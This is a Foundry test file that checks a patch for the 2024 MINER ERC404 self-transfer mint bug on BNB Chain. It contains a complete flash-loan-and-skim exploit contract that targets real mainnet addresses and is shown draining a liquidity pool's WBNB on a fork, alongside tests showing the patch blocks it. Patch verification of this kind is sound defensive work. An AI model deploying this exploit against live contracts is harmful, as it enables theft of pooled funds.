// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the MINER (ERC404 / ERC_X) self-transfer mint, BSC, Feb 2024.
//
// The fix (patch/fix.diff): ERCX._update() reads `_balances[to]` AFTER it has written
// `_balances[from]`, instead of caching both up front. A self-transfer (from == to) then
// nets to zero instead of minting `value`. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/ERC_X.sol) compiled with the
// on-chain contract's exact compiler settings, immutables carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground runs
// in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-02-MINER_bsc_exp --match-path test/MINER_bsc_patch.sol -vv

interface IERC20Like {
    function approve(address spender, uint256 value) external returns (bool);
    function transfer(address to, uint256 value) external returns (bool);
    function balanceOf(address owner) external view returns (uint256);
}

interface IMinerLike is IERC20Like {
    function tokensOfOwner(address owner) external view returns (uint256[] memory);
    function maxWallet() external view returns (uint256);
    function setMaxWallet(uint256 percent) external;
    function owner() external view returns (address);
}

interface IRouterLike {
    function swapTokensForExactTokens(
        uint256 amountOut,
        uint256 amountInMax,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);
}

interface IPairLike {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function skim(address to) external;
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
}

interface IDVMLike {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

IERC20Like constant WBNB = IERC20Like(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IRouterLike constant ROUTER = IRouterLike(0x10ED43C718714eb63d5aA57B78B54704E256024E);
address constant DODO = 0x81917eb96b397dFb1C6000d28A5bc08c0f05fC1d;
IMinerLike constant MINER = IMinerLike(0x7C0BFb9fF0aF660D76fb2bd8865E9b49ff033045);
IPairLike constant PAIR = IPairLike(0x2BA9d4a8C41C60B71ff7Df2c3F54B008644b954e);

/// The DeFiHackLabs attack from test/MINER_bsc_exp.sol (testExploit + DPPFlashLoanCall),
/// moved into its own contract so it can run against both versions. Logic and constants
/// are unchanged.
contract MINERAttacker {
    function run() external {
        MINER.approve(address(ROUTER), type(uint256).max);
        WBNB.approve(address(ROUTER), type(uint256).max);
        IDVMLike(DODO).flashLoan(10 * 1e18, 0, address(this), abi.encode(0x3078));
    }

    function DPPFlashLoanCall(address, uint256 baseAmount, uint256, bytes calldata) external {
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(MINER);
        ROUTER.swapTokensForExactTokens(10 * 1e12, baseAmount, path, address(this), block.timestamp);

        uint256 index = 1;
        while (index <= 50) {
            uint256 balance = MINER.balanceOf(address(this));
            MINER.transfer(address(PAIR), balance);
            PAIR.skim(address(PAIR));
            index++;
        }

        PAIR.swap(0, 3_500_751_853_374_879_579, address(this), "");
        WBNB.transfer(DODO, 10 * 1e18);
    }
}

contract MINERPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x7c0bfb9ff0af660d76fb2bd8865e9b49ff033045.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 36_111_183 - 1);
        vm.label(address(MINER), "MINER");
        vm.label(address(PAIR), "MINER/WBNB pair");
        vm.label(address(WBNB), "WBNB");
        vm.label(DODO, "DODO");
    }

    function _applyPatch() internal {
        vm.etch(address(MINER), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original MINER the attack drains the pool's WBNB.
    function test_vulnerable_exploitDrainsPool() public {
        uint256 pairWbnbBefore = WBNB.balanceOf(address(PAIR));
        MINERAttacker attacker = new MINERAttacker();
        attacker.run();

        uint256 profit = WBNB.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: pair WBNB before", pairWbnbBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB after", WBNB.balanceOf(address(PAIR)), 18);
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", profit, 18);
        assertEq(profit, 3_500_751_852_984_842_483, "attacker keeps ~3.5 WBNB");
        assertLt(WBNB.balanceOf(address(PAIR)), 0.001 ether, "pool WBNB is drained");
    }

    /// The same attack against the patched MINER: the final swap fails the K check and the
    /// whole flash loan unwinds. The pool keeps its WBNB and MINER.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairWbnbBefore = WBNB.balanceOf(address(PAIR));
        uint256 pairMinerBefore = MINER.balanceOf(address(PAIR));
        MINERAttacker attacker = new MINERAttacker();

        vm.expectRevert(bytes("Pancake: K"));
        attacker.run();

        emit log_named_decimal_uint("patched: pair WBNB after", WBNB.balanceOf(address(PAIR)), 18);
        emit log_named_decimal_uint("patched: attacker WBNB", WBNB.balanceOf(address(attacker)), 18);
        assertEq(WBNB.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(WBNB.balanceOf(address(PAIR)), pairWbnbBefore, "pool keeps its WBNB");
        assertEq(MINER.balanceOf(address(PAIR)), pairMinerBefore, "pool MINER balance unchanged");
    }

    /// Buys `amountOut` MINER for `who` through the PancakeSwap router.
    function _buy(address who, uint256 amountOut) internal {
        deal(address(WBNB), who, 1 ether);
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(MINER);
        vm.startPrank(who, who);
        WBNB.approve(address(ROUTER), type(uint256).max);
        ROUTER.swapTokensForExactTokens(amountOut, 1 ether, path, who, block.timestamp);
        vm.stopPrank();
        assertEq(MINER.balanceOf(who), amountOut, "bought");
    }

    /// The mechanism the attack relies on is gone: with a 1e13 excess on the pair, 50 rounds of
    /// skim(pair) leave the pair's MINER balance exactly where it was (no doubling).
    function test_patched_skimIntoPairDoesNotInflate() public {
        _applyPatch();
        // Same seed as the attack: buy 1e13 wei of MINER and push it into the pair.
        _buy(address(this), 1e13);
        MINER.transfer(address(PAIR), 1e13);
        (uint112 reserve0,,) = PAIR.getReserves();
        uint256 balBefore = MINER.balanceOf(address(PAIR));
        assertEq(balBefore - reserve0, 1e13, "pair holds a 1e13 excess");

        for (uint256 i = 0; i < 50; i++) {
            PAIR.skim(address(PAIR));
        }

        emit log_named_uint("patched: pair MINER excess after 50 skims", MINER.balanceOf(address(PAIR)) - reserve0);
        assertEq(MINER.balanceOf(address(PAIR)), balBefore, "self-transfers do not mint");
    }

    /// Honest users on the live configuration (maxWallet = 0 at this block, so holders stay
    /// below one whole token): buy, transfer and self-transfer keep exact ERC20 balances.
    function test_patched_transfersStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        _buy(alice, 0.5 ether);

        vm.prank(alice, alice);
        MINER.transfer(bob, 0.2 ether);
        assertEq(MINER.balanceOf(alice), 0.3 ether, "alice debited");
        assertEq(MINER.balanceOf(bob), 0.2 ether, "bob credited");

        // A self-transfer is a no-op (on the original code it mints 0.1 MINER).
        vm.prank(alice, alice);
        MINER.transfer(alice, 0.1 ether);
        assertEq(MINER.balanceOf(alice), 0.3 ether, "self-transfer leaves the balance unchanged");
    }

    /// The NFT side still tracks whole tokens. The owner first raises maxWallet to 2% of supply
    /// with the token's own setMaxWallet() (at this block it is 0, which blocks NFT mints).
    function test_patched_nftLedgerTracksBalances() public {
        _applyPatch();
        vm.prank(MINER.owner());
        MINER.setMaxWallet(2);
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");

        _buy(alice, 5.5 ether);
        assertEq(MINER.tokensOfOwner(alice).length, 5, "5 NFTs for 5.5 MINER");

        vm.prank(alice, alice);
        MINER.transfer(bob, 2.5 ether);
        assertEq(MINER.balanceOf(alice), 3 ether, "alice debited");
        assertEq(MINER.balanceOf(bob), 2.5 ether, "bob credited");
        assertEq(MINER.tokensOfOwner(alice).length, 3, "alice keeps 3 NFTs");
        assertEq(MINER.tokensOfOwner(bob).length, 2, "bob gets 2 NFTs");

        // Self-transfer of 1.5 MINER: balance and NFT count unchanged.
        vm.prank(alice, alice);
        MINER.transfer(alice, 1.5 ether);
        assertEq(MINER.balanceOf(alice), 3 ether, "self-transfer leaves the balance unchanged");
        assertEq(MINER.tokensOfOwner(alice).length, 3, "self-transfer leaves the NFT count unchanged");
    }
}
